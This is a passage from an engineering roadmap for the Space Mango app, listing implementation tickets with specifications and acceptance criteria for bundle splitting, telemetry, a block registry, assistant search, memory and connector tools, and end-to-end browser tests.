- **Wave:** W2 · **Priority:** P1 · **Owner Role:** Frontend Performance Engineer · **Dependencies:** `V41-06` (for lazy blocks) · **Closes:** `D3`
- **Product Demand:** Makes Space Mango feel instant on first load (desktop & mobile) instead of forcing users to download Recharts, Tiptap, and legacy V2 code before seeing their Space.
- **Architectural & Structural Demand:** Enforces strict bundle budgets in CI so future block additions never regress initial load time.
- **Technical Specification:**
  1. Lazy-load heavy dependencies via `React.lazy` + `Suspense` with calm skeletons: Tiptap (`LivingDocCard`), Recharts (`blocks/chart`), TanStack Table (`blocks/table`), `RowDetailDrawer`, `CustomWidgetFrame`, `PopoutCardPage`, and `CommandPalette`.
  2. Configure Vite `build.rollupOptions.output.manualChunks` separating `vendor-react`, `vendor-tiptap`, `vendor-recharts`, `vendor-tanstack`, and `vendor-supabase`.
  3. Gate legacy V2 routes (`TaskWorkspace`, `AppGallery`) behind `ENABLE_LEGACY_V2_BUNDLE` (default `false`; dynamic import only when `?v2=1` is present).
  4. Add CI bundle-size check script (`scripts/check-bundle-budget.js`) failing if initial authenticated Desk JS exceeds **220 KB gzip**, plus Lighthouse CI gate enforcing **LCP `<= 2.5s`** on preview deploys. Polish Suspense fallbacks with calm tactile skeletons.
- **Owned Files:** `apps/space-mango-web/vite.config.ts`, `apps/space-mango-web/src/App.tsx`, `scripts/check-bundle-budget.js`, `.github/workflows/ci.yml`
- **Architectural Decision (Locked):** Route-level + block-level `React.lazy` splitting with explicit Vite `manualChunks` (`vendor-react`, `vendor-tiptap`, `vendor-recharts`, `vendor-tanstack`, `vendor-supabase`) and `ENABLE_LEGACY_V2_BUNDLE=false` by default — enforced by automated JS-size and Lighthouse LCP CI gates.
- **Hard Acceptance Criteria:**
  - [ ] Initial authenticated Desk route JS drops from `~571 KB` gzip to **`<= 220 KB` gzip** (`scripts/check-bundle-budget.js` passes in CI).
  - [ ] Lighthouse CI on preview deploy verifies **LCP `<= 2.5s`** on Moto G Power / Fast 3G profile.
  - [ ] Visiting a Space without charts or docs downloads `0 KB` of Recharts/Tiptap chunks; Suspense fallbacks render calm tactile skeletons.

**`V41-05` — Latency, Token & Web Vitals Telemetry**
- **Wave:** W2 · **Priority:** P1 · **Owner Role:** Full-Stack Observability Engineer · **Dependencies:** `V41-02` · **Closes:** `D3`, `D11`
- **Product Demand:** Replaces unverified speed promises (`<1.5s` TTFT, `3–6s` Space ready) with real p50/p75/p95 production measurements.
- **Architectural & Structural Demand:** Piggybacks on existing `ai_usage_ledger` and `v3_subagent_jobs` tables (zero new observability vendor) plus a lightweight client Web Vitals beacon.
- **Technical Specification:**
  1. Additive migration `supabase/migrations/202612010002_v41_telemetry_columns.sql`: add `ttft_ms int`, `total_ms int`, `tokens_in int`, `tokens_out int`, `model_used text`, `fallback_count int DEFAULT 0` to `ai_usage_ledger`; add `started_at timestamptz`, `ready_at timestamptz`, `repair_count int DEFAULT 0` to `v3_subagent_jobs`.
  2. Instrument `nebula-orchestrator.js` and `subagent-runtime.js` to record exact timestamps and token/model metadata on every turn/job.
  3. Add `apps/space-mango-web/src/lib/vitals.ts` reporting LCP, INP, and CLS via `navigator.sendBeacon` (sampled, zero PII) to `POST /api/v3/telemetry/vitals`.
  4. Document canonical p50/p75/p95 SQL queries in §8.
- **Owned Files:** `supabase/migrations/202612010002_v41_telemetry_columns.sql`, `apps/fluid-workspace/modules/v3/{nebula-orchestrator.js,subagent-runtime.js,router.js}`, `apps/space-mango-web/src/lib/vitals.ts`
- **Architectural Decision (Locked):** Extend existing `ai_usage_ledger` and `v3_subagent_jobs` tables (zero external APM vendor) and sample client Web Vitals beacons at **10%** via `navigator.sendBeacon` to keep write QPS minimal.
- **Hard Acceptance Criteria:**
  - [ ] Every Nebula turn and Builder job writes non-null `ttft_ms`/`total_ms`/`tokens_in`/`tokens_out`/`model_used` or `started_at`/`ready_at`/`repair_count`.
  - [ ] Client Web Vitals beacon samples at 10%, strips all PII, and never blocks main-thread rendering.
  - [ ] Documented §8 SQL query returns real p50/p75/p95 numbers from Supabase.

**`V41-17` — Internal Monorepo Package Extraction (`@space-mango/spec`)**
- **Wave:** W2 (First in W2 before `V41-14`) · **Priority:** P1 · **Owner Role:** Core Platform Architect · **Dependencies:** `OD-6` · **Closes:** `OD-6`, `D8`
- **Product Demand:** Eliminates frontend/backend schema drift bugs permanently while keeping instant hot-reload developer velocity.
- **Architectural & Structural Demand:** Extracts Space Mango's core moat (`AppSpec`, `AppSpecDiff`, Approval AST, Remix sanitizer) out of the legacy `zero-dom-virtual-layout` root package into a zero-coupling, 1-command-publishable internal workspace package (`packages/space-spec`).
- **Technical Specification:**
  1. Enable `"workspaces": ["packages/*", "apps/*"]` (or `["packages/*"]`) in root `package.json`.
  2. Create `packages/space-spec/` (`name: "@space-mango/spec"`, `"private": true`, pure ESM + TypeScript declarations, **only** `zod` as runtime dependency — zero React, DB, or HTTP imports).
  3. Move `src/v3/*` into `packages/space-spec/src/` and keep `src/v3/index.ts` as a thin re-export so existing root `./v3` consumers and `npm run smoke:package` remain 100% backward-compatible.
  4. Update `apps/fluid-workspace` and `apps/space-mango-web` to import `@space-mango/spec`, and **delete** the duplicated 799-line `apps/space-mango-web/src/features/v3-desk/types.ts` completely (moving any thin UI-only view-state types to `desk/ui-types.ts`).
- **Owned Files:** `package.json`, `packages/space-spec/**`, `src/v3/index.ts`, `apps/fluid-workspace/package.json`, `apps/space-mango-web/package.json`, `apps/space-mango-web/src/features/v3-desk/{types.ts (deleted),desk/ui-types.ts}`
- **Architectural Decision (Locked):** Extract `@space-mango/spec` as an **internal monorepo workspace package** (`"private": true`, pure ESM + `zod` only, zero DB/React/network deps) instead of a separate Git repo/npm publish cycle (`OD-6`), and delete the duplicated 799-line `types.ts` completely.
- **Hard Acceptance Criteria:**
  - [ ] `packages/space-spec` has `0` imports from `apps/*`, React, Postgres, or network libraries.
  - [ ] `apps/space-mango-web/src/features/v3-desk/types.ts` is completely deleted; both backend and frontend import exclusively from `@space-mango/spec` (UI-only types in `desk/ui-types.ts`).
  - [ ] `npm test`, `npm run smoke:package`, and `npm --prefix apps/space-mango-web run build` all exit `0`.

**`V41-14` — Unified Discriminated Block Registry (`defineBlock`) & Layout Containers**
- **Wave:** W2 (After `V41-17`) · **Priority:** P1 · **Owner Role:** Core Schema & Builder Engineer · **Dependencies:** `V41-17` · **Closes:** `D14`, `D2`
- **Product Demand:** Unlocks true Notion-style multi-column dashboards and mixed prose + live-app layouts while preventing broken or hallucinated block props on DeepSeek-class models.
- **Architectural & Structural Demand:** Adopts OpenUI's 3 best architectural patterns directly on `AppSpec` JSON (zero external UI library): single Zod `defineBlock` source of truth, bounded composable layout containers, and auto-generated Builder prompt + docs (`AGENTS.md` compliance).
- **Technical Specification:**
  1. Create `packages/space-spec/src/block-registry.ts` implementing `defineBlock({ type, category, description, embeddableInDoc, propsSchema, validateRefs })` for all blocks across 4 categories:
     - **Layout (`children[]`, max depth `3`):** `stack`, `columns`, `section`
     - **Prose & Docs:** `living-doc` (`docId`), `callout`, `rich-text`, `divider`
     - **Live Data & Actions (by AppSpec ID only):** `table`, `kanban`, `calendar`, `gallery`, `timeline`, `chart`, `metric-row`, `form`, `quick-log`, `checklist`, `progress-bar`, `streak-badge`, `filter-bar`, `poll`, `card-link`, `button-row`, `reaction-bar`
     - **Escape Hatch:** `custom-widget`
  2. Replace the untyped 60-key `SpaceBlockProps` bag with the discriminated union derived from `blockRegistry`.
  3. Add tree-aware `AppSpecDiff` ops (`insert_block`, `update_block`, `move_block`, `remove_block`).
  4. Export `generateBuilderBlockCatalog()` from `@space-mango/spec` and wire `builder.js` to consume it (zero hand-written block grammar in prompts). On `AppSpecDiff` validation failure, run an in-memory `dryRun` and feed **only the exact failing field/path error delta** into the 1-shot repair pass (never resend the entire `AppSpec`).
  5. Add a deterministic `migrateLegacyOpenUiView(view, doc)` converter for existing Spaces containing `view.openui` strings, then **delete** `apps/space-mango-web/src/features/v3-desk/OpenUiViewRenderer.tsx`.
- **Owned Files:** `packages/space-spec/src/{block-registry.ts,space-document.ts}`, `apps/fluid-workspace/modules/v3/builder.js`, `apps/space-mango-web/src/features/v3-desk/OpenUiViewRenderer.tsx` (deleted), `tests/v3-space-document.test.js`
- **Architectural Decision (Locked):** Adopt **Unified JSON Block Tree + `defineBlock` Zod Registry** inside `@space-mango/spec` (retiring `@openuidev/*` DSL and deleting `OpenUiViewRenderer.tsx`, `OD-1`); bound layout nesting to `maxDepth: 3`; use in-memory `dryRun` + exact error-path delta for 1-shot Builder repairs (never resend full `AppSpec`).
- **Hard Acceptance Criteria:**
  - [ ] Untyped `[key: string]: unknown` `SpaceBlockProps` bag is removed; invalid block props fail Zod validation deterministically.
  - [ ] Nested `columns([living-doc, table])` and `stack([metric-row, columns([chart, kanban])])` validate up to depth `3` and reject depth `> 3`.
  - [ ] `OpenUiViewRenderer.tsx` deleted; legacy seeded Spaces with `view.openui` migrate cleanly via `migrateLegacyOpenUiView()` with `0` visual regressions.
  - [ ] `builder.js` prompt block catalog is generated from `blockRegistry` and repair pass receives only failing error-path deltas (verified by unit test).

**`V41-06` — Frontend Block SDK Decomposition (`BlockRenderer.tsx` → `blocks/<type>/`)**
- **Wave:** W2 (Parallel with / immediately consuming `V41-14`) · **Priority:** P1 · **Owner Role:** Frontend Architecture Engineer · **Dependencies:** `V41-14` · **Closes:** `D8`
- **Product Demand:** Enables rapid, bug-free addition of new blocks and lazy code-splitting per block type.
- **Architectural & Structural Demand:** Breaks the 4,134-line `BlockRenderer.tsx` monolith into an extractable internal Block SDK with compile-time exhaustiveness against `@space-mango/spec`.
- **Technical Specification:**
  1. Split `BlockRenderer.tsx` into `apps/space-mango-web/src/features/v3-desk/blocks/<type>/index.tsx` (one folder per block type, each `<= 400` lines), plus `blocks/BlockNode.tsx` recursive renderer handling `stack`, `columns`, `section` containers cleanly.
  2. Build `blocks/registry.ts` typed as `Record<BlockType, () => Promise<...>>` using **raw `() => import(...)` lazy factories only** (zero static barrel re-exports, preventing circular-import chunk collapse with `LivingDocCard`) so TypeScript fails the build if a schema block has no renderer.
  3. Wrap heavy blocks (`chart`, `table`, `living-doc`, `custom-widget`) in `React.lazy` + error boundary, and lazy-mount below-fold Living Doc embeds via `IntersectionObserver`.
- **Owned Files:** `apps/space-mango-web/src/features/v3-desk/blocks/**`, `apps/space-mango-web/src/features/v3-desk/BlockRenderer.tsx` (thin re-export `< 50` lines)
- **Architectural Decision (Locked):** `blocks/registry.ts` holds **raw `() => import(...)` lazy factories only** (zero static barrel `index.ts` re-exports, eliminating circular-chunk collapse with `LivingDocCard`), paired with compile-time `Record<BlockType, ...>` exhaustiveness and `IntersectionObserver` lazy-mounting for below-fold Living Doc embeds.
- **Hard Acceptance Criteria:**
  - [ ] No file under `blocks/` exceeds `400` lines (`BlockRenderer.tsx` `< 50` lines).
  - [ ] Exhaustive `Record<BlockType, ...>` type check passes `tsc -b`; Vite build produces distinct lazy chunks for `chart`, `table`, `living-doc`, and `custom-widget` with `0` circular-import warnings.
  - [ ] Rendering an erroring block displays a calm inline fallback without crashing sibling blocks.

**`V41-15` — Universal Notion-Like Living Doc Integration**
- **Wave:** W2 (After `V41-14` + `V41-06`) · **Priority:** P1 · **Owner Role:** Frontend Docs & Editor Engineer · **Dependencies:** `V41-14`, `V41-06` · **Closes:** `D14`, `D8`
- **Product Demand:** Delivers the true *"Notion for apps and agents"* experience: users can type `/` inside any Living Doc to embed *any* live block (table, kanban, calendar, poll, progress bar, custom widget), AND combine a Living Doc right next to live trackers in a multi-column Card view.
- **Architectural & Structural Demand:** Deletes the duplicated 6-item embed switch and `case "space-embed"` translation shim so Cards, Living Docs, and Nebula Chat all render through the single `<BlockNode />` component.
- **Technical Specification:**
  1. Refactor `SpaceEmbedNode` in `LivingDocCard.tsx` to store `{ block: SpaceBlock }` (validated against `@space-mango/spec`, strictly referencing AppSpec IDs — zero inline row data) and render directly via `<BlockNode />` (with backward-compatible reader for legacy 6-component `spaceEmbed` attrs).
  2. Auto-generate the Tiptap `/` slash-insert menu from `blockRegistry.filter(b => b.embeddableInDoc)`.
  3. Update `redactRestrictedDocEmbeds()` in `@space-mango/spec` to inspect `node.attrs.block` entity/query/card references and redact unauthorized embeds server-side.
  4. Implement `blocks/living-doc/` so `living-doc` renders seamlessly inside `columns`/`stack` Card views.
  5. Wire 1-click **"Pin to Card"** and **"Insert into Doc"** actions on Nebula Chat block outputs.
- **Owned Files:** `apps/space-mango-web/src/features/v3-desk/LivingDocCard.tsx`, `apps/space-mango-web/src/features/v3-desk/blocks/living-doc/**`, `packages/space-spec/src/space-document.ts`, `apps/space-mango-web/src/features/v3-desk/NebulaMessageBlocks.tsx`
- **Architectural Decision (Locked):** Unify Cards, Living Docs (`/`), and Nebula Chat pins on **one `<BlockNode />` renderer** storing `{ block: SpaceBlock }` by AppSpec ID only (zero inline row data; permanently delete the 6-item `case "space-embed"` translation shim).
- **Hard Acceptance Criteria:**
  - [ ] All `embeddableInDoc` blocks (20+) appear in the auto-generated Tiptap `/` menu and render live data via `<BlockNode />` with `$0-LLM` updates.
  - [ ] `case "space-embed"` shim is completely deleted; legacy 6-component `spaceEmbed` docs still open and render cleanly.
  - [ ] Restricted embeds inside a Living Doc are stripped server-side for unauthorized roles (`redactRestrictedDocEmbeds` test passes).
  - [ ] A Card view with `columns([living-doc, table])` renders side-by-side cleanly on desktop and stacks cleanly on mobile; 1-click **Pin to Card** / **Insert into Doc** works from Chat.

**`V41-07` — `SpaceDesk.tsx` Decomposition & `ChatRuntime` Adapter**
- **Wave:** W2 · **Priority:** P1 · **Owner Role:** Frontend Architecture Engineer · **Dependencies:** `V41-06` · **Closes:** `D8`
- **Product Demand:** Eliminates fragile UI regressions in the core Desk shell and makes chat UX enhancements fast to ship.
- **Architectural & Structural Demand:** Breaks the 4,523-line `SpaceDesk.tsx` monolith into modular hooks/components and isolates chat transport behind a clean `ChatRuntime` adapter (`send`, `stop`, `retry`, `decide`, `subscribe`) so `assistant-ui` remains a low-cost future option if ever needed.
- **Technical Specification:**
  1. Extract `desk/useDeskState.ts`, `desk/useChatRuntime.ts` (`ChatRuntime` interface), `desk/useRealtimeSpace.ts` (**strictly 1 multiplexed Supabase Realtime channel per open Space** — never per embedded block), `desk/CardShell.tsx`, `desk/CardMenu.tsx`, `desk/ShareSheet.tsx`, and `desk/ChatPanel.tsx`.
  2. Consolidate scattered `useState` calls into a typed reducer/store with clear action boundaries.
  3. Reduce `SpaceDesk.tsx` to a thin composition shell (`<= 400` lines).
- **Owned Files:** `apps/space-mango-web/src/features/v3-desk/SpaceDesk.tsx`, `apps/space-mango-web/src/features/v3-desk/desk/**`
- **Architectural Decision (Locked):** Isolate chat transport behind a thin `ChatRuntime` interface (`OD-1` — keeping `assistant-ui` reversible without migration tax) and enforce **strictly 1 multiplexed Supabase Realtime channel per open Space** inside `useRealtimeSpace` (never per Card or embedded block).
- **Hard Acceptance Criteria:**
  - [ ] `SpaceDesk.tsx` `<= 400` lines; every extracted file under `desk/` `<= 600` lines.
  - [ ] Opening a Space with 5 Cards and 10 Living Doc embeds creates exactly `1` Space Realtime channel (verified in test/DevTools).
  - [ ] Zero regressions across Space switching, Card minimize/expand, Draft preview, Share/Remix, and Nebula streaming.

**`V41-16` — Keyboard Shortcuts & `$0-LLM` Quick Command System**
- **Wave:** W2 (After `V41-07`) · **Priority:** P2 · **Owner Role:** Frontend UX Engineer · **Dependencies:** `V41-07` · **Closes:** Power-user UX & Accessibility
- **Product Demand:** Gives power users Notion-grade navigation speed (`Mod+K` Quick Jump, `Mod+J` Chat, `Mod+1..9` Cards, `Mod+[/]` tabs, `Mod+/` help) without adding a single pixel of permanent chrome.
- **Architectural & Structural Demand:** Single declarative `desk/shortcuts.ts` registry drives listener bindings, `CommandPalette`, and `ShortcutHelpModal` — zero duplicated shortcut definitions.
- **Technical Specification:**
  1. Create `desk/shortcuts.ts` + `desk/useKeyboardShortcuts.ts` with platform normalization (`⌘` macOS / `Ctrl` Win·Linux), strict focus guard (ignore non-modifier keys inside `<input>`, `<textarea>`, `<select>`, `[contenteditable="true"]`, and Tier-B iframes), and deterministic `Escape` layer stack.
  2. Implement `desk/CommandPalette.tsx` (`Mod+K`, lazy-loaded, `$0-LLM` fuzzy search over authorized Spaces, Cards, Home Pins, and `$0-LLM` micro-actions like `> new poll` / `> add card`). Ship **`Mod+K` + `Mod+J` + `Escape` stack** as the V4.1 core gate; secondary chords & `ShortcutHelpModal` ship opportunistically without blocking W2b exit.
  3. Wire into `SpaceDesk.tsx` and `PopoutCardPage.tsx` per §7.5.L shortcut table; obey locked 8-term consumer vocabulary strictly.
- **Owned Files:** `apps/space-mango-web/src/features/v3-desk/desk/{shortcuts.ts,useKeyboardShortcuts.ts,CommandPalette.tsx,ShortcutHelpModal.tsx}`, `apps/space-mango-web/src/features/v3-desk/{SpaceDesk.tsx,PopoutCardPage.tsx}`
- **Architectural Decision (Locked):** Single declarative `desk/shortcuts.ts` registry powering `Mod+K` Quick Jump (with `$0-LLM` micro-actions), `Mod+J` Chat toggle, and deterministic `Escape` stack as the **V4.1 hard gate**; secondary chords & cheat sheet ship opportunistically without blocking W2b exit.
- **Hard Acceptance Criteria:**
  - [ ] `Mod+K` Quick Jump (Space/Card/Pin search + `> new poll` / `> add card`), `Mod+J` Chat toggle, and deterministic `Escape` layer stack work on macOS & Win/Linux without hijacking browser/Tiptap essentials (`Mod+C/V/X/Z/F/R/W/T/B/I/U`).
  - [ ] Typing `?` or single keys inside a Tiptap Living Doc, form input, or focused Tier-B iframe never triggers global shortcuts.
  - [ ] Zero internal jargon in Command Palette labels (strict §1.2 vocabulary).

**`V41-08` — Dual-Store Contract Parity, Backend Split & Lint Zero**
- **Wave:** W2 · **Priority:** P1 · **Owner Role:** Backend Platform Engineer · **Dependencies:** `V41-17` · **Closes:** `D8`, `D12`
- **Product Demand:** Prevents production-only Postgres bugs caused by silent behavior divergence between the in-memory test store (`3,839` lines) and Postgres store (`2,903` lines).
- **Architectural & Structural Demand:** Aligns backend folder structure 1:1 with §3 extractable module boundaries (`spaces`, `records`, `docs`, `nebula`, `jobs`, `polls`, `pins`) and enforces identical behavior via a shared contract test suite.
- **Technical Specification:**
  1. Author `apps/fluid-workspace/test/store.contract.test.js` testing all CRUD, revisions, drafts, docs optimistic locking, idempotent `clientId` messages, jobs, polls, home pins, and ACLs — executable against **both** in-memory store and Postgres (local Supabase or test schema).
  2. Split `postgres-store.js` and `store.js` into `modules/v3/store/{spaces,records,docs,nebula,jobs,polls,pins}.js` (each `<= 600` lines).
  3. Split `nebula-tools.js` (`2,048` lines) into `modules/v3/tools/<tool-name>.js` + `index.js` registry.
  4. Resolve all 6 pre-existing ESLint errors in `apps/space-mango-web` (`SettingsPage`, `NebulaAssistant`, `CompanionCard`, `LivingDocCard`) and enable `max-lines` (`800` warn / `1200` error) + lint gate in CI.
- **Owned Files:** `apps/fluid-workspace/modules/v3/store/**`, `apps/fluid-workspace/modules/v3/tools/**`, `apps/fluid-workspace/test/store.contract.test.js`, `apps/space-mango-web/src/**` (6 lint fixes), `.github/workflows/ci.yml`
- **Architectural Decision (Locked):** Split `nebula-tools.js` first (unblocking `V41-18`), modularize both stores 1:1 with §3 domain ownership (`spaces`, `records`, `docs`, `nebula`, `jobs`, `polls`, `pins`), and enforce identical behavior via one shared `store.contract.test.js` suite (including Supavisor single-transaction `SET LOCAL` RLS checks).
- **Hard Acceptance Criteria:**
  - [ ] `store.contract.test.js` passes 100% identically against both in-memory and Postgres stores (covering CRUD, drafts, docs optimistic locking, idempotent `clientId`, jobs, polls, home pins, and ACLs).
  - [ ] Every split backend module is `<= 600` lines; existing `v3-router.test.js` + `v4-features.test.js` pass 100%.
  - [ ] `npm --prefix apps/space-mango-web run lint` exits `0` with `0` errors and CI enforces `max-lines` (`800` warn / `1200` error).

---

**`V41-18` — Personal Assistant Cross-Space Search, Briefing, Memory & Connector Tools (`11 → 14` Tools)**
- **Wave:** W2 (After `V41-08` tool split) · **Priority:** P1 (Core Personal Assistant UX) · **Owner Role:** AI Runtime & Backend Engineer · **Dependencies:** `V41-08`, `V41-02` · **Closes:** `D15`
- **Product Demand:** Makes Nebula a true everyday personal assistant across a user's entire life and work (*"What's on my plate this week across all my Spaces?"*, *"How is my Goa move + home renovation going?"*, *"Where did I save the plumber's number?"*, *"Check my Google Calendar tomorrow"*, *"Forget my diet preference"*), answering directly from real Spaces, Living Docs, Memory, and Connectors instead of forcing users to hunt Space by Space or accidentally triggering unwanted Space builds.
- **Architectural & Structural Demand:** Expands `modules/v3/tools/` cleanly from `11 → 14` standalone Zod-typed tools with strict caller-scoped RLS/ACL enforcement, zero cross-tenant or owner-token leakage, and an explicit prompt policy separating **Answer-First Assistance** from **App Building**.
- **Technical Specification:**
  1. **Tool #12 — `search_my_spaces` (`modules/v3/tools/search-my-spaces.js`):** Deterministic `$0-LLM` cross-Space search & briefing tool accepting `{ query?, mode: 'search' | 'briefing', horizonDays?: number, spaceIds?: string[] }`. Add an indexed generated `due_at` column on `space_records` so briefings execute as **1 bounded SQL query (`LIMIT 50`)** across all caller-authorized Spaces (never a 20-Space loop), strictly stripping unauthorized Cards/Entities server-side.
  2. **Tool #13 — `manage_memory` (`modules/v3/tools/manage-memory.js`):** Accepts `{ action: 'recall' | 'remember' | 'forget', query?, fact?, memoryId? }` wired directly to `modules/v3/memory.js` (`memory_episodes` + `memory_edges`, bi-temporal supersession on updates, hard-delete on `forget`, PII/secret regex guard). Must pass `V41-09`'s 20-pair memory recall/supersession benchmark as part of `V41-18` acceptance.
  3. **Tool #14 — `query_connector` (`modules/v3/tools/query-connector.js`):** Read-only lookup across already-wired adapters in `connectorPool` (no new OAuth setup UI in V4.1; per-actor encrypted credentials only — never borrows owner tokens), enforcing a **`<= 4 KiB`** projected output cap before returning to LLM context. Any requested external write or cross-Space mutation must route through `propose_action` (`action_card`) / Approval AST.
  4. **Answer-First Policy, Space Outlines & Tool-Result Compaction (`nebula-orchestrator.js`):** (a) Inject a compact **~150-token Space Outline** (`buildSpaceOutline(doc)`: Card titles/IDs, Entity/field names, Doc titles/IDs) instead of dumping full `SpaceDocument` JSON; (b) compact resolved `tool_result` bodies older than 3 turns into 1-line summaries during 20-turn hydration (zero DB migration; rolling DB checkpoint summarizer deferred until telemetry shows >10% threads exceed 20 turns); (c) explicitly instruct Nebula that informational, coaching, planning, or status queries MUST first gather real context via `search_my_spaces` / `manage_memory` / `query_connector` and reply warmly in plain English — offering to create or update a Card only as an optional next step (`propose_action`), never auto-dispatching `create_space`.
- **Owned Files:** `apps/fluid-workspace/modules/v3/tools/{search-my-spaces.js,manage-memory.js,query-connector.js,index.js}`, `apps/fluid-workspace/modules/v3/{nebula-orchestrator.js,store/search.js}`, `apps/fluid-workspace/test/v4-features.test.js`
- **Architectural Decision (Locked):** Execute cross-Space briefings as **1 bounded indexed SQL query (`LIMIT 50`)** using a generated `due_at` column on `space_records` (never a 20-Space loop); inject ~150-token `buildSpaceOutline()` instead of full `SpaceDocument` JSON; compact `tool_result` bodies >3 turns in-memory (deferring DB thread-checkpoint summarizer until telemetry warrants it); expose only already-wired `connectorPool` adapters with `<= 4 KiB` output cap.
- **Hard Acceptance Criteria:**
  - [ ] Cross-Space briefing executes as 1 bounded SQL query (`LIMIT 50`) returning records, `due_at` items, and Living Doc excerpts across `>= 2` Spaces in `<150ms` while excluding unauthorized Cards (`403`/stripped).
  - [ ] `manage_memory` passes `V41-09`'s 20-pair recall & supersession benchmark (`>= 80%` top-3, `0` stale superseded facts) and explicit *"Forget X"* removes `X` from subsequent turns.
  - [ ] `query_connector` executes read-only queries (`<= 4 KiB` output cap) using caller credentials only and refuses direct writes without `propose_action` confirmation.
  - [ ] Pure life/process questions return helpful grounded answers with `0` spurious `create_space` dispatches; resolved `tool_result` bodies >3 turns old are compacted in hydration.

---

###### Wave 3 — Proof, Real-Browser Verification, Telemetry & AI Evals

**`V41-09` — Temporal Memory Honesty & Recall Verification**
- **Wave:** W3 · **Priority:** P2 · **Owner Role:** Memory & Data Engineer · **Dependencies:** `OD-4`, `V41-08` · **Closes:** `D7`
- **Product Demand:** Ensures Nebula's *"Remembered from earlier"* recall actually works reliably when users state preferences or update facts later, without over-promising unimplemented vector search.
- **Architectural & Structural Demand:** Resolves the discrepancy between HNSW DDL in migrations and text-only `searchMemory()` execution.
- **Technical Specification:**
  1. Run a 20-pair recall & supersession benchmark (preference capture, exact SKU/name recall, fact correction *"I eat fish now"*, hard forget).
  2. If text/graph recall `< 80%` top-3 (or `OD-4` approves shipping): wire async post-turn embedding writer (`embed()` via Vercel AI SDK) + Postgres HNSW + `tsvector` RRF query in `memory.js`.
  3. If text/graph recall `>= 80%` and `OD-4` defers vectors: explicitly mark `pgvector` HNSW `[DEFERRED]` across §1.1.8, §2.1, §3, and §6.1.
- **Owned Files:** `apps/fluid-workspace/modules/v3/memory.js`, `evals/memory-recall.json`, `MASTER_DOCUMENTATION.md`
- **Architectural Decision (Locked):** Keep `pgvector` HNSW **deferred (`OD-4`)** unless the 20-pair recall benchmark shows indexed `tsvector`/trigram + `memory_edges` retrieval falls below `80%` top-3.
- **Hard Acceptance Criteria:**
  - [ ] 20-pair recall & supersession eval passes `>= 80%` top-3 (or `>= 90%` if vector writer is shipped) with `0` stale superseded facts returned.
  - [ ] `MASTER_DOCUMENTATION.md` memory claims match exact shipped retrieval implementation.

**`V41-10` — Real-Browser Playwright V4 E2E Suite**
- **Wave:** W3 · **Priority:** P1 · **Owner Role:** QA Automation Engineer · **Dependencies:** `V41-01`, `V41-06`, `V41-07`, `V41-15`, `V41-16` · **Closes:** `D9`
- **Product Demand:** Verifies real user flows in real browsers (Chromium + WebKit) instead of relying solely on Node HTTP mocks.
- **Architectural & Structural Demand:** Provides a regression safety net for every future refactor and release, running automatically against Vercel preview deployments in CI.
- **Technical Specification:**
  1. Author Playwright specs under `tests/browser/v4/`:
     - `day0-build.spec.ts`: prompt → async shaping tile → Ready tile → open Card → add record.
     - `multiturn-nebula.spec.ts`: typo prompt (`"make me home renovation all"`) → confirm via `"yes"` AND via button click without conflating open Space; Stop/Retry leaves 0 duplicates.
     - `living-doc-blocks.spec.ts`: `/` slash insert of live table/poll inside Living Doc + multi-column `Columns([LivingDoc, Table])`.
     - `tier-b-widget.spec.ts`: sandboxed iframe `MessageChannel` read/write, `requestAction` host modal, CSP blocks external `Image` beacon, and 2-tab Supabase Realtime sync.
     - `portability-shortcuts.spec.ts`: Move/Copy Card, Home Pins reorder, `/popout/:spaceId/:cardId`, Share `/s/:token` → Remix, and `Mod+K`/`Mod+J`/`Escape` shortcuts.
  2. Wire suite into `.github/workflows/ci.yml` against preview/local server with trace artifacts on failure.
- **Owned Files:** `tests/browser/v4/**`, `.github/workflows/ci.yml`
- **Architectural Decision (Locked):** Run Playwright V4 E2E against **deterministic mocked LLM fixtures in PR CI** (zero flaky external LLM calls on PRs) and against live preview + DeepSeek in nightly smoke runs.
- **Hard Acceptance Criteria:**
  - [ ] All 5 Playwright specs (`day0-build`, `multiturn-nebula`, `living-doc-blocks`, `tier-b-widget` incl. CSP exfil block + 2-tab Realtime sync, `portability-shortcuts`) pass 100% on Chromium and WebKit in PR CI with `0` console errors and `0` unexpected HTTP `>= 400` responses.
  - [ ] Failure trace artifacts upload automatically in GitHub Actions.

**`V41-11` — Product Telemetry & Weekly Active Spaces (WAS) Funnel**
- **Wave:** W1 *(pulled forward from W3 — zero dependency on `V41-08`)* · **Priority:** P0 · **Owner Role:** Product Analytics Engineer · **Dependencies:** None · **Closes:** `D11`
- **Product Demand:** Captures baseline Day-0 → Day-7 activation (`prompt_submitted → first_record_added`, target `>= 60%`) and **Weekly Active Spaces (WAS)** *before* W2 refactors begin.
- **Architectural & Structural Demand:** Privacy-safe, tenant-scoped `product_events` table in Supabase Postgres (zero third-party tracker bloat, zero PII or user record values ever logged), with client-side event batching (`flush` every 5s / `pagehide`) to halve API write QPS.
- **Technical Specification:**
  1. Additive migration `supabase/migrations/202612010003_v41_product_events.sql`: `public.product_events (id bigserial PK, tenant_id text, user_id uuid, space_id text, event_name text NOT NULL, props_json jsonb DEFAULT '{}', created_at timestamptz DEFAULT now())` with RLS and `(tenant_id, event_name, created_at DESC)` index.
  2. Implement typed `apps/space-mango-web/src/lib/track.ts` + server-side `POST /api/v3/telemetry/events` emitting the exact §7.5.D taxonomy (`prompt_submitted`, `space_build_dispatched`, `space_ready`, `first_record_added`, `share_link_created`, `remix_completed`, `build_failed`, `diff_draft_discarded`, `rate_limited_shown`, etc.) gated by `ENABLE_PRODUCT_TELEMETRY`.
  3. Document the WAS & Day-0 → Day-7 funnel SQL queries in §8.
- **Owned Files:** `supabase/migrations/202612010003_v41_product_events.sql`, `apps/space-mango-web/src/lib/track.ts`, `apps/fluid-workspace/modules/v3/router.js`
- **Architectural Decision (Locked):** Ship in **W1** (zero dependency on `V41-08`) using a privacy-safe Postgres `product_events` table with client-side 5-second / `pagehide` batching (`0` third-party analytics SDKs, `0` PII or record values).
- **Hard Acceptance Criteria:**
  - [ ] Every event in §7.5.D fires on its corresponding user action, batches client-side before flushing, and stores strictly allow-listed non-PII properties.
  - [ ] Documented WAS & Day-0 → Day-7 funnel SQL queries (`prompt_submitted → first_record_added`, target `>= 60%`) return accurate cohort counts on test data.

**`V41-12` — Automated LLM Quality & Safety Eval Harness**
- **Wave:** W3 · **Priority:** P1 · **Owner Role:** AI Quality Engineer · **Dependencies:** `V41-02`, `V41-14` · **Closes:** `D11`
- **Product Demand:** Enables safe, measured prompt edits and the planned post-Phase-1 switch off DeepSeek-class models without silently regressing routing, layout quality, security, or brand voice.
